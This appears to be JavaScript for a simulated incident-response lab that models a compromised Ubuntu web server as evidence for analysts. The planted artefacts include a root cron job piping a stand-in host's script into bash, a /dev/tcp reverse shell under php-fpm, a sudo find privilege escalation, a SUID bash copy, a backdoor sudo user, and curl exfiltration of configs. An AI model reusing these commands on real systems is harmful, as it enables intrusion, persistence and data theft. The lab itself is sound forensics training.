  var UNITS = ['UNIT FILE                              STATE   VENDOR PRESET', 'apparmor.service                       enabled enabled', 'auditd.service                         enabled enabled', 'cron.service                           enabled enabled', 'mysql.service                          enabled enabled', 'networkd-dispatcher.service            enabled enabled', 'nginx.service                          enabled enabled', 'php8.1-fpm.service                     enabled enabled', 'rsyslog.service                        enabled enabled', 'ssh.service                            enabled enabled', 'systemd-networkd.service               enabled enabled', 'systemd-resolved.service               enabled enabled', 'systemd-timesyncd.service              enabled enabled', 'wazuh-agent.service                    enabled enabled', 'apt-daily-upgrade.timer                enabled enabled', 'apt-daily.timer                        enabled enabled', 'dpkg-db-backup.timer                   enabled enabled', 'e2scrub_all.timer                      enabled enabled', 'fstrim.timer                           enabled enabled', 'logrotate.timer                        enabled enabled', 'motd-news.timer                        enabled enabled', 'phpsessionclean.timer                  enabled enabled', '', '22 unit files listed.'];
  function status(unit, desc, pid, extra, since) {
    return ['\u25cf ' + unit + ' - ' + desc, '     Loaded: loaded (/lib/systemd/system/' + unit + '; enabled; vendor preset: enabled)', '     Active: active (running) since ' + (since || 'Tue 2027-02-09 12:18:43 UTC; 2 weeks 1 day ago'), '   Main PID: ' + pid].concat(extra).join('\n');
  }
  function systemctlFn(args, ctx) {
    var a = args.filter(function (x) { return x !== '--no-pager' && x !== '-l' && x !== '--full'; }).join(' ');
    if (/^list-timers( --all)?$/.test(a)) return TIMERS.join('\n');
    if (/^list-unit-files( --state=enabled| --type=service| --type=timer)*$/.test(a)) return UNITS.join('\n');
    var sm = /^status (\S+?)(\.service)?$/.exec(a);
    if (sm) {
      var u = sm[1];
      if (u === 'nginx') return status('nginx.service', 'A high performance web server and a reverse proxy server', '1210 (nginx)', ['      Tasks: 2 (limit: 4558)', '     Memory: 8.1M', '        CPU: 2min 14.512s', '     CGroup: /system.slice/nginx.service', '             \u251c\u25001210 "nginx: master process /usr/sbin/nginx -g daemon on; master_process on;"', '             \u2514\u25001211 "nginx: worker process"', '', 'Feb 22 16:35:15 kst-web-01 systemd[1]: Reloading A high performance web server and a reverse proxy server...', 'Feb 22 16:35:15 kst-web-01 systemd[1]: Reloaded A high performance web server and a reverse proxy server.']);
      if (u === 'cron') return status('cron.service', 'Regular background program processing daemon', '811 (cron)', ['      Tasks: 1 (limit: 4558)', '     Memory: 1.9M', '     CGroup: /system.slice/cron.service', '             \u2514\u2500811 /usr/sbin/cron -f -P', '', 'Feb 24 14:00:01 kst-web-01 CRON[42261]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)', 'Feb 24 14:00:01 kst-web-01 CRON[42262]: (root) CMD (/usr/bin/curl -fsS http://pkg-mirror.test/k.sh | /bin/bash >/dev/null 2>&1)', 'Feb 24 14:00:03 kst-web-01 CRON[42261]: pam_unix(cron:session): session closed for user root', 'Feb 24 14:09:01 kst-web-01 CRON[42270]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)', 'Feb 24 14:15:01 kst-web-01 CRON[42277]: (root) CMD (/usr/bin/curl -fsS http://pkg-mirror.test/k.sh | /bin/bash >/dev/null 2>&1)']);
      if (u === 'ssh' || u === 'sshd') return status('ssh.service', 'OpenBSD Secure Shell server', '901 (sshd)', ['      Tasks: 1 (limit: 4558)', '     Memory: 6.4M', '     CGroup: /system.slice/ssh.service', '             \u2514\u2500901 "sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups"', '', 'Feb 24 02:11:40 kst-web-01 sshd[41767]: Accepted password for sysops from 198.51.100.88 port 50112 ssh2', 'Feb 24 02:11:40 kst-web-01 sshd[41767]: pam_unix(sshd:session): session opened for user sysops(uid=1004) by (uid=0)', 'Feb 24 02:39:02 kst-web-01 sshd[41767]: pam_unix(sshd:session): session closed for user sysops']);
      if (u === 'auditd') return status('auditd.service', 'Security Auditing Service', '780 (auditd)', ['      Tasks: 2 (limit: 4558)', '     Memory: 1.2M', '     CGroup: /system.slice/auditd.service', '             \u2514\u2500780 /sbin/auditd']);
      if (u === 'php8.1-fpm') return status('php8.1-fpm.service', 'The PHP 8.1 FastCGI Process Manager', '1702 (php-fpm8.1)', ['     Status: "Processes active: 1, idle: 1, Requests: 48211, slow: 0, Traffic: 0req/sec"', '      Tasks: 5 (limit: 4558)', '     CGroup: /system.slice/php8.1-fpm.service', '             \u251c\u25001702 "php-fpm: master process (/etc/php/8.1/fpm/php-fpm.conf)"', '             \u251c\u25001844 "php-fpm: pool www"', '             \u251c\u25001845 "php-fpm: pool www"', '             \u251c\u250041438 sh -c "bash -c \'bash -i >& /dev/tcp/198.51.100.88/4444 0>&1\'"', '             \u2514\u250041439 "bash -i"']);
      if (u === 'wazuh-agent') return status('wazuh-agent.service', 'Wazuh agent', '1102 (wazuh-execd)', ['      Tasks: 31 (limit: 4558)', '     CGroup: /system.slice/wazuh-agent.service']);
      return { err: 'Unit ' + u + '.service could not be found.', code: 4 };
    }
    if (/^(start|stop|restart|reload|disable|enable|mask|kill)\b/.test(a)) return { err: 'Kestrel Terminal: containment actions are not run on this evidence copy. Write them in the ticket.', code: 1 };
    return { err: 'systemctl: that command is not available in this lab.\nTry: systemctl list-timers, systemctl list-unit-files --state=enabled, systemctl status nginx|cron|ssh|php8.1-fpm|auditd', code: 1 };
  }

  var RULES = ['-w /etc/passwd -p wa -k identity', '-w /etc/shadow -p wa -k identity', '-w /etc/group -p wa -k identity', '-w /etc/sudoers -p wa -k sudoers', '-w /etc/sudoers.d -p wa -k sudoers', '-w /etc/cron.d -p wa -k cron', '-w /var/spool/cron -p wa -k cron', '-w /var/www/html -p wa -k webroot', '-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=-1 -F key=rootcmd', '-a always,exit -F arch=b64 -S chmod,fchmod,fchmodat -F auid>=1000 -F auid!=-1 -F key=perm_mod'];

  function ev(serial, time, key, o) {
    var e = { serial: serial, time: time, key: key, syscall: 'execve', ppid: 41125, pid: 41126, auid: 1003, uid: 0, euid: 0, tty: 'pts0', ses: 14, comm: 'sh', exe: '/usr/bin/dash', cwd: '/home/svc_deploy' };
    for (var k in o) e[k] = o[k];
    return e;
  }
  var AUDIT = [
    ev(5486, '2027-02-23 03:52:40.318', 'rootcmd', { ppid: 41124, pid: 41125, comm: 'find', exe: '/usr/bin/find', proctitle: 'find . -exec /bin/sh -p ; -quit', argv: ['find', '.', '-exec', '/bin/sh', '-p', ';', '-quit'] }),
    ev(5490, '2027-02-23 03:52:40.331', 'rootcmd', { proctitle: '/bin/sh -p', argv: ['/bin/sh', '-p'] }),
    ev(5502, '2027-02-23 03:55:02.209', 'rootcmd', { ppid: 41126, pid: 41129, comm: 'useradd', exe: '/usr/sbin/useradd', proctitle: 'useradd -m -s /bin/bash sysops', argv: ['useradd', '-m', '-s', '/bin/bash', 'sysops'] }),
    ev(5503, '2027-02-23 03:55:02.231', 'identity', { syscall: 'openat', exit: 5, ppid: 41126, pid: 41129, comm: 'useradd', exe: '/usr/sbin/useradd', proctitle: 'useradd -m -s /bin/bash sysops', paths: [{ name: '/etc/', inode: 393217, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/group+', inode: 393334, mode: 'file,644', nametype: 'CREATE' }] }),
    ev(5504, '2027-02-23 03:55:02.240', 'identity', { syscall: 'openat', exit: 5, ppid: 41126, pid: 41129, comm: 'useradd', exe: '/usr/sbin/useradd', proctitle: 'useradd -m -s /bin/bash sysops', paths: [{ name: '/etc/', inode: 393217, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/passwd+', inode: 393336, mode: 'file,644', nametype: 'CREATE' }] }),
    ev(5505, '2027-02-23 03:55:02.247', 'identity', { syscall: 'openat', exit: 5, ppid: 41126, pid: 41129, comm: 'useradd', exe: '/usr/sbin/useradd', proctitle: 'useradd -m -s /bin/bash sysops', paths: [{ name: '/etc/', inode: 393217, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/shadow+', inode: 393337, mode: 'file,640', ogid: 42, nametype: 'CREATE' }] }),
    ev(5510, '2027-02-23 03:55:19.433', 'identity', { syscall: 'openat', exit: 4, ppid: 41126, pid: 41136, comm: 'passwd', exe: '/usr/bin/passwd', proctitle: 'passwd sysops', paths: [{ name: '/etc/', inode: 393217, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/nshadow', inode: 393341, mode: 'file,640', ogid: 42, nametype: 'CREATE' }] }),
    ev(5515, '2027-02-23 03:55:40.140', 'identity', { syscall: 'openat', exit: 5, ppid: 41126, pid: 41148, comm: 'usermod', exe: '/usr/sbin/usermod', proctitle: 'usermod -aG sudo sysops', paths: [{ name: '/etc/', inode: 393217, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/group+', inode: 393345, mode: 'file,644', nametype: 'CREATE' }] }),
    ev(5521, '2027-02-23 03:58:21.114', 'sudoers', { syscall: 'openat', exit: 3, proctitle: '/bin/sh -p', paths: [{ name: '/etc/sudoers.d/', inode: 393217, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/sudoers.d/90-sysops', inode: 393322, mode: 'file,644', nametype: 'CREATE' }] }),
    ev(5533, '2027-02-23 04:00:52.640', 'rootcmd', { ppid: 41126, pid: 41152, comm: 'cp', exe: '/usr/bin/cp', proctitle: 'cp /usr/bin/bash /var/tmp/.sysd', argv: ['cp', '/usr/bin/bash', '/var/tmp/.sysd'] }),
    ev(5534, '2027-02-23 04:01:10.512', 'perm_mod', { syscall: 'fchmodat', ppid: 41126, pid: 41153, comm: 'chmod', exe: '/usr/bin/chmod', proctitle: 'chmod 4755 /var/tmp/.sysd', paths: [{ name: '/var/tmp/.sysd', inode: 262311, mode: 'file,755', nametype: 'NORMAL' }] }),
    ev(5541, '2027-02-23 04:05:33.142', 'webroot', { syscall: 'openat', exit: 3, proctitle: '/bin/sh -p', paths: [{ name: '/var/www/html/assets/img/', inode: 263004, mode: 'dir,755', nametype: 'PARENT' }, { name: '/var/www/html/assets/img/thumb.php', inode: 263117, mode: 'file,644', nametype: 'CREATE' }] }),
    ev(5544, '2027-02-23 04:05:40.077', 'rootcmd', { ppid: 41126, pid: 41156, comm: 'chown', exe: '/usr/bin/chown', proctitle: 'chown www-data:www-data /var/www/html/assets/img/thumb.php', argv: ['chown', 'www-data:www-data', '/var/www/html/assets/img/thumb.php'] }),
    ev(5549, '2027-02-23 04:09:47.880', 'cron', { syscall: 'openat', exit: 3, proctitle: '/bin/sh -p', paths: [{ name: '/etc/cron.d/', inode: 393220, mode: 'dir,755', nametype: 'PARENT' }, { name: '/etc/cron.d/nginx-cache', inode: 393330, mode: 'file,644', nametype: 'CREATE' }] }),
    ev(6214, '2027-02-24 02:12:30.201', 'rootcmd', { ppid: 41770, pid: 41790, auid: 1004, uid: 1004, euid: 0, gid: 1004, ses: 21, comm: '.sysd', exe: '/var/tmp/.sysd', cwd: '/home/sysops', proctitle: '/var/tmp/.sysd -p', argv: ['/var/tmp/.sysd', '-p'] }),
    ev(6217, '2027-02-24 02:12:41.774', 'rootcmd', { ppid: 41790, pid: 41795, auid: 1004, uid: 1004, euid: 0, gid: 1004, ses: 21, comm: 'id', exe: '/usr/bin/id', cwd: '/home/sysops', proctitle: 'id', argv: ['id'] }),
    ev(6228, '2027-02-24 02:14:09.530', 'rootcmd', { ppid: 41790, pid: 41801, auid: 1004, uid: 1004, euid: 0, gid: 1004, ses: 21, comm: 'tar', exe: '/usr/bin/tar', cwd: '/home/sysops', proctitle: 'tar czf /tmp/.c.tgz /var/www/html/config /etc/nginx', argv: ['tar', 'czf', '/tmp/.c.tgz', '/var/www/html/config', '/etc/nginx'] }),
    ev(6229, '2027-02-24 02:14:09.536', 'rootcmd', { ppid: 41801, pid: 41802, auid: 1004, uid: 1004, euid: 0, gid: 1004, ses: 21, comm: 'gzip', exe: '/usr/bin/gzip', cwd: '/home/sysops', proctitle: 'gzip', argv: ['gzip'] }),
    ev(6240, '2027-02-24 02:16:55.118', 'rootcmd', { ppid: 41790, pid: 41810, auid: 1004, uid: 1004, euid: 0, gid: 1004, ses: 21, comm: 'curl', exe: '/usr/bin/curl', cwd: '/home/sysops', proctitle: 'curl -s -T /tmp/.c.tgz http://pkg-mirror.test/up/', argv: ['curl', '-s', '-T', '/tmp/.c.tgz', 'http://pkg-mirror.test/up/'] }),
    ev(6246, '2027-02-24 02:17:20.904', 'rootcmd', { ppid: 41790, pid: 41812, auid: 1004, uid: 1004, euid: 0, gid: 1004, ses: 21, comm: 'rm', exe: '/usr/bin/rm', cwd: '/home/sysops', proctitle: 'rm -f /tmp/.c.tgz', argv: ['rm', '-f', '/tmp/.c.tgz'] })
  ];

  function lines() { return Array.prototype.slice.call(arguments).join('\n') + '\n'; }
  var M = '2026-11-02 09:14', WEB = '2026-11-18 16:20';
  var bins = ['chfn', 'chsh', 'fusermount3', 'gpasswd', 'mount', 'newgrp', 'passwd', 'pkexec', 'su', 'sudo', 'umount'];
  var fsSpec = {
    '/etc/hostname': 'kst-web-01\n',
    '/etc/timezone': 'Etc/UTC\n',
    '/etc/hosts': lines('127.0.0.1 localhost', '127.0.1.1 kst-web-01', '172.16.10.10 kst-web-01.dmz.kestrelmfg.example kst-web-01', '', '::1     ip6-localhost ip6-loopback', 'ff02::1 ip6-allnodes', 'ff02::2 ip6-allrouters'),
    '/etc/os-release': lines('PRETTY_NAME="Ubuntu 22.04.5 LTS"', 'NAME="Ubuntu"', 'VERSION_ID="22.04"', 'VERSION="22.04.5 LTS (Jammy Jellyfish)"', 'VERSION_CODENAME=jammy', 'ID=ubuntu', 'ID_LIKE=debian', 'HOME_URL="https://www.ubuntu.com/"', 'UBUNTU_CODENAME=jammy'),
    '/etc/passwd': { mtime: '2027-02-23 03:55:02', lines: ['root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'bin:x:2:2:bin:/bin:/usr/sbin/nologin', 'sys:x:3:3:sys:/dev:/usr/sbin/nologin', 'sync:x:4:65534:sync:/bin:/bin/sync', 'games:x:5:60:games:/usr/games:/usr/sbin/nologin', 'man:x:6:12:man:/var/cache/man:/usr/sbin/nologin', 'lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin', 'mail:x:8:8:mail:/var/mail:/usr/sbin/nologin', 'news:x:9:9:news:/var/spool/news:/usr/sbin/nologin', 'uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin', 'proxy:x:13:13:proxy:/bin:/usr/sbin/nologin', 'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', 'backup:x:34:34:backup:/var/backups:/usr/sbin/nologin', 'list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin', 'irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin', 'gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin', 'nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin', '_apt:x:100:65534::/nonexistent:/usr/sbin/nologin', 'systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin', 'systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin', 'messagebus:x:103:104::/nonexistent:/usr/sbin/nologin', 'systemd-timesync:x:104:105:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin', 'pollinate:x:105:1::/var/cache/pollinate:/bin/false', 'sshd:x:106:65534::/run/sshd:/usr/sbin/nologin', 'syslog:x:107:113::/home/syslog:/usr/sbin/nologin', 'uuidd:x:108:114::/run/uuidd:/usr/sbin/nologin', 'tcpdump:x:109:115::/nonexistent:/usr/sbin/nologin', 'tss:x:110:116:TPM software stack,,,:/var/lib/tpm:/bin/false', 'landscape:x:111:117::/var/lib/landscape:/usr/sbin/nologin', 'usbmux:x:112:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin', 'mysql:x:113:119:MySQL Server,,,:/nonexistent:/bin/false', 'wazuh:x:114:120::/var/ossec:/sbin/nologin', 'lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false', 'analyst:x:1000:1000:SOC IR console account,,,:/home/analyst:/bin/bash', 'jsmith:x:1001:1001:Jordan Smith,,,:/home/jsmith:/bin/bash', 'svc_deploy:x:1003:1003:Deployment service,,,:/home/svc_deploy:/bin/bash', 'sysops:x:1004:1004::/home/sysops:/bin/bash'] },
    '/etc/group': { mtime: '2027-02-23 03:55:40', lines: ['root:x:0:', 'daemon:x:1:', 'bin:x:2:', 'sys:x:3:', 'adm:x:4:syslog,analyst', 'tty:x:5:', 'disk:x:6:', 'lp:x:7:', 'mail:x:8:', 'news:x:9:', 'uucp:x:10:', 'man:x:12:', 'proxy:x:13:', 'kmem:x:15:', 'dialout:x:20:', 'cdrom:x:24:', 'sudo:x:27:jsmith,sysops', 'audio:x:29:', 'www-data:x:33:', 'backup:x:34:', 'operator:x:37:', 'list:x:38:', 'irc:x:39:', 'src:x:40:', 'gnats:x:41:', 'shadow:x:42:', 'utmp:x:43:', 'video:x:44:', 'plugdev:x:46:', 'staff:x:50:', 'games:x:60:', 'users:x:100:', 'nogroup:x:65534:', 'systemd-journal:x:101:', 'systemd-network:x:102:', 'systemd-resolve:x:103:', 'messagebus:x:104:', 'systemd-timesync:x:105:', 'syslog:x:113:', 'crontab:x:118:', 'mysql:x:119:', 'wazuh:x:120:', 'lxd:x:999:', 'analyst:x:1000:', 'jsmith:x:1001:', 'svc_deploy:x:1003:', 'sysops:x:1004:'] },
    '/etc/shadow': { mode: '640', group: 'shadow', mtime: '2027-02-23 03:55:19', lines: ['root:*:20400:0:99999:7:::', 'daemon:*:20400:0:99999:7:::', 'www-data:*:20400:0:99999:7:::', 'sshd:*:20400:0:99999:7:::', 'syslog:*:20400:0:99999:7:::', 'mysql:!:20400::::::', 'wazuh:!:20400::::::', 'analyst:$y$j9T$Kp2bW8rQ0xLm5sVe$4nH7cJ1dRz9TqY3uBf6kXw0aGm2oS8lPv5iNe1tDh7C:20400:0:99999:7:::', 'jsmith:$y$j9T$Rr7aM3kQw1zN8eXs$Gq5vT0bL9cHn2yK4uJm6pF8dS1wZ3aE7oI0xVr5Ct2B:20410:0:99999:7:::', 'svc_deploy:$y$j9T$Bn4uE7rT2wQx9mLs$Hs2kV8nP0cJz6yR1tG5dF3aW9qL7bM0xUe4iO8vNr6Y:20375:0:99999:7:::', 'sysops:$y$j9T$Wd9oF2tY6pRk1vHs$Lz3mQ7eX0bN5cT8uJ2kG6aV9sP1dR4fW7yH0iM3oEq5Z:20507:0:99999:7:::'] },
    '/etc/sudoers': { mode: '440', lines: ['#', '# This file MUST be edited with the \'visudo\' command as root.', '#', 'Defaults\tenv_reset', 'Defaults\tmail_badpass', 'Defaults\tsecure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin"', 'Defaults\tuse_pty', '', '# User privilege specification', 'root\tALL=(ALL:ALL) ALL', '', '# Allow members of group sudo to execute any command', '%sudo\tALL=(ALL:ALL) ALL', '', '@includedir /etc/sudoers.d'] },
    '/etc/sudoers.d/': { mode: '750', mtime: '2027-02-23 03:58:21' },
    '/etc/sudoers.d/README': { mode: '440', lines: ['#', '# Files in /etc/sudoers.d are parsed in sorted lexical order.', '# Use visudo -f to edit them.'] },
    '/etc/sudoers.d/90-svc-deploy': { mode: '440', mtime: '2026-10-14 15:12', lines: ['# Deployment job: reload nginx after a release (CHG-2026-0918)', 'svc_deploy ALL=(root) NOPASSWD: /usr/bin/systemctl reload nginx, /usr/bin/find'] },
    '/etc/sudoers.d/90-sysops': { mode: '644', mtime: '2027-02-23 03:58:21', inode: 393322, content: 'sysops ALL=(ALL) NOPASSWD:ALL\n' },
    '/etc/sudoers.d/95-soc-ir': { mode: '440', mtime: '2026-11-02 09:20', lines: ['# SOC incident response console account (CHG-2026-1187)', 'analyst ALL=(ALL) NOPASSWD: ALL'] },
    '/etc/crontab': { lines: ['# /etc/crontab: system-wide crontab', '# Unlike any other crontab you don\'t have to run the `crontab\'', '# command to install the new version when you edit this file', '# and files in /etc/cron.d. These files also have username fields,', '# that none of the other crontabs do.', '', 'SHELL=/bin/sh', '', '# Example of job definition:', '# .---------------- minute (0 - 59)', '# |  .------------- hour (0 - 23)', '# |  |  .---------- day of month (1 - 31)', '# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...', '# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat', '# |  |  |  |  |', '# *  *  *  *  * user-name command to be executed', '17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly', '25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }', '47 6\t* * 7\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }', '52 6\t1 * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }', '#'] },
    '/etc/cron.d/': { mtime: '2027-02-23 04:09:47' },
    '/etc/cron.d/.placeholder': { content: '# DO NOT EDIT OR REMOVE\n# This file is a simple placeholder to keep dpkg from removing this directory\n' },
    '/etc/cron.d/e2scrub_all': { lines: ['30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron', '10 3 * * * root test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r'] },
    '/etc/cron.d/php': { lines: ['# /etc/cron.d/php@PHP_VERSION@: crontab fragment for PHP', '#  This purges session files in session.save_path older than X,', '#  where X is defined in seconds as the largest value of', '#  session.gc_maxlifetime from all your SAPI php.ini files', '#  or 24 minutes if not defined.', '', '# Look for and purge old sessions every 30 minutes', '09,39 *     * * *     root   [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi'] },
    '/etc/cron.d/nginx-cache': { mtime: '2027-02-23 04:09:47', inode: 393330, lines: ['# nginx cache maintenance', '*/15 * * * * root /usr/bin/curl -fsS http://pkg-mirror.test/k.sh | /bin/bash >/dev/null 2>&1'] },
    '/etc/cron.hourly/.placeholder': '# DO NOT EDIT OR REMOVE\n',
    '/etc/cron.daily/apt-compat': { mode: '755', lines: ['#!/bin/sh', 'set -e', '# Systemd systems use a systemd timer unit which is preferable to', '# run. We want to randomize the apt update and unattended-upgrade', '# runs as much as possible to avoid hitting the mirrors all at the', '# same time.', 'if [ -d /run/systemd/system ]; then', '    exit 0', 'fi'] },
    '/etc/cron.daily/logrotate': { mode: '755', lines: ['#!/bin/sh', '# skip in favour of systemd timer', 'if [ -d /run/systemd/system ]; then', '    exit 0', 'fi', '/usr/sbin/logrotate /etc/logrotate.conf'] },
    '/etc/cron.daily/dpkg': { mode: '755', lines: ['#!/bin/sh', '# Skip if systemd is running.', 'if [ -d /run/systemd/system ]; then', '    exit 0', 'fi', '/usr/libexec/dpkg/dpkg-db-backup'] },
    '/etc/cron.weekly/man-db': { mode: '755', lines: ['#!/bin/sh', 'set -e', 'if [ -d /run/systemd/system ]; then', '    exit 0', 'fi'] },
    '/etc/cron.monthly/.placeholder': '# DO NOT EDIT OR REMOVE\n',
    '/etc/audit/auditd.conf': { mode: '640', lines: ['log_file = /var/log/audit/audit.log', 'log_format = ENRICHED', 'log_group = adm', 'priority_boost = 4', 'flush = INCREMENTAL_ASYNC', 'freq = 50', 'num_logs = 5', 'max_log_file = 8', 'max_log_file_action = ROTATE'] },
    '/etc/audit/rules.d/kestrel.rules': { mode: '640', mtime: '2026-11-02 10:02', lines: ['## Kestrel baseline audit rules for internet-facing Linux servers', '-w /etc/passwd -p wa -k identity', '-w /etc/shadow -p wa -k identity', '-w /etc/group -p wa -k identity', '-w /etc/sudoers -p wa -k sudoers', '-w /etc/sudoers.d/ -p wa -k sudoers', '-w /etc/cron.d/ -p wa -k cron', '-w /var/spool/cron/ -p wa -k cron', '-w /var/www/html/ -p wa -k webroot', '-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k rootcmd', '-a always,exit -F arch=b64 -S chmod,fchmod,fchmodat -F auid>=1000 -F auid!=unset -k perm_mod'] },
    '/etc/ssh/sshd_config': { lines: ['# This is the sshd server system-wide configuration file.  See', '# sshd_config(5) for more information.', '', 'Include /etc/ssh/sshd_config.d/*.conf', '', '#Port 22', '#ListenAddress 0.0.0.0', '', '# Authentication:', '#LoginGraceTime 2m', '#PermitRootLogin prohibit-password', '#MaxAuthTries 6', '', '#PubkeyAuthentication yes', '', '# To disable tunneled clear text passwords, change to no here!', 'PasswordAuthentication yes', '#PermitEmptyPasswords no', '', 'KbdInteractiveAuthentication no', '', 'UsePAM yes', '', 'X11Forwarding yes', 'PrintMotd no', '', 'AcceptEnv LANG LC_*', '', 'Subsystem\tsftp\t/usr/lib/openssh/sftp-server'] },
    '/etc/ssh/sshd_config.d/': {},
    '/etc/nginx/nginx.conf': { lines: ['user www-data;', 'worker_processes auto;', 'pid /run/nginx.pid;', 'include /etc/nginx/modules-enabled/*.conf;', '', 'events {', '\tworker_connections 768;', '}', '', 'http {', '\tsendfile on;', '\ttcp_nopush on;', '\ttypes_hash_max_size 2048;', '\tserver_tokens off;', '\tinclude /etc/nginx/mime.types;', '\tdefault_type application/octet-stream;', '\tssl_protocols TLSv1.2 TLSv1.3;', '\tssl_prefer_server_ciphers on;', '\taccess_log /var/log/nginx/access.log;', '\terror_log /var/log/nginx/error.log;', '\tgzip on;', '\tinclude /etc/nginx/conf.d/*.conf;', '\tinclude /etc/nginx/sites-enabled/*;', '}'] },
    '/etc/nginx/sites-available/kestrelmfg': { lines: ['server {', '\tlisten 80;', '\tserver_name www.kestrelmfg.example kestrelmfg.example;', '\treturn 301 https://$host$request_uri;', '}', '', 'server {', '\tlisten 443 ssl;', '\tserver_name www.kestrelmfg.example kestrelmfg.example;', '\tssl_certificate /etc/ssl/kestrel/www.kestrelmfg.example.crt;', '\tssl_certificate_key /etc/ssl/kestrel/www.kestrelmfg.example.key;', '\troot /var/www/html;', '\tindex index.php;', '', '\tlocation / {', '\t\ttry_files $uri $uri/ /index.php?$args;', '\t}', '', '\tlocation ~ \\.php$ {', '\t\tinclude snippets/fastcgi-php.conf;', '\t\tfastcgi_pass unix:/run/php/php8.1-fpm.sock;', '\t}', '', '\tlocation ~ /\\. {', '\t\tdeny all;', '\t}', '}'] },
    '/etc/nginx/sites-enabled/kestrelmfg': { link: '/etc/nginx/sites-available/kestrelmfg' },
    '/etc/php/8.1/fpm/pool.d/www.conf': { lines: ['[www]', 'user = www-data', 'group = www-data', 'listen = /run/php/php8.1-fpm.sock', 'listen.owner = www-data', 'listen.group = www-data', 'pm = dynamic', 'pm.max_children = 5', 'pm.start_servers = 2', 'pm.min_spare_servers = 1', 'pm.max_spare_servers = 3'] },
    '/home/': {},
    '/home/analyst/': { owner: 'analyst', group: 'analyst', mode: '750', mtime: '2027-02-24 14:28' },
    '/home/analyst/.bashrc': { owner: 'analyst', group: 'analyst', lines: ['# ~/.bashrc: executed by bash(1) for non-login shells.', 'HISTCONTROL=ignoreboth', 'HISTSIZE=1000', 'HISTFILESIZE=2000', "alias ll='ls -alF'"] },
    '/home/analyst/notes.txt': { owner: 'analyst', group: 'analyst', mtime: '2027-02-24 14:28', lines: ['KST-IR-2027-0224-01  KST-WEB-01', 'Snapshot taken 14:30 UTC by Marcus Chen. Everything outside ~ and /tmp is read-only.', 'Use sudo for root-only evidence (audit log, other users\' homes, btmp).', 'Write your findings here:  echo "..." >> ~/notes.txt'] },
    '/home/jsmith/': { owner: 'jsmith', group: 'jsmith', mode: '750', mtime: '2027-02-22 15:20' },
    '/home/jsmith/.bash_history': { owner: 'jsmith', group: 'jsmith', mode: '600', mtime: '2027-02-22 15:20', lines: ['sudo apt update', 'sudo apt list --upgradable'] },
    '/home/jsmith/.bashrc': { owner: 'jsmith', group: 'jsmith', lines: ['# ~/.bashrc', 'HISTSIZE=1000'] },
    '/home/jsmith/.ssh/': { owner: 'jsmith', group: 'jsmith', mode: '700', mtime: '2026-11-05 10:00' },
    '/home/jsmith/.ssh/authorized_keys': { owner: 'jsmith', group: 'jsmith', mode: '600', mtime: '2026-11-05 10:00', content: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIM4hZr8v0kQ2yWb7pLx1sN6eT3uF9cJ5mD0aG8iR2oVq jsmith@KST-IT-WS-003\n' },
    '/home/svc_deploy/': { owner: 'svc_deploy', group: 'svc_deploy', mode: '750', mtime: '2027-02-23 04:21' },
    '/home/svc_deploy/.bash_history': { owner: 'svc_deploy', group: 'svc_deploy', mode: '600', mtime: '2027-02-23 04:21:05', lines: ['id', 'uname -a', 'cat /etc/os-release', 'sudo -l', 'sudo find . -exec /bin/sh -p \\; -quit', 'exit'] },
    '/home/svc_deploy/.ssh/': { owner: 'svc_deploy', group: 'svc_deploy', mode: '700', mtime: '2026-10-14 15:00' },
    '/home/svc_deploy/.ssh/authorized_keys': { owner: 'svc_deploy', group: 'svc_deploy', mode: '600', mtime: '2026-10-14 15:00', content: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB2dQ7mN1xV4kR9sY0cW6pL3tH8eJ5fA2uG7oZ1bK4nE deploy@kst-deploy-job\n' },
    '/home/svc_deploy/release.sh': { owner: 'svc_deploy', group: 'svc_deploy', mode: '750', mtime: '2026-10-14 15:05', lines: ['#!/bin/bash', '# Called by the deployment job from 10.10.40.22 after rsync', 'set -e', 'sudo /usr/bin/systemctl reload nginx', 'echo "reloaded $(date -u)"'] },
    '/home/sysops/': { owner: 'sysops', group: 'sysops', mode: '750', mtime: '2027-02-24 02:39' },
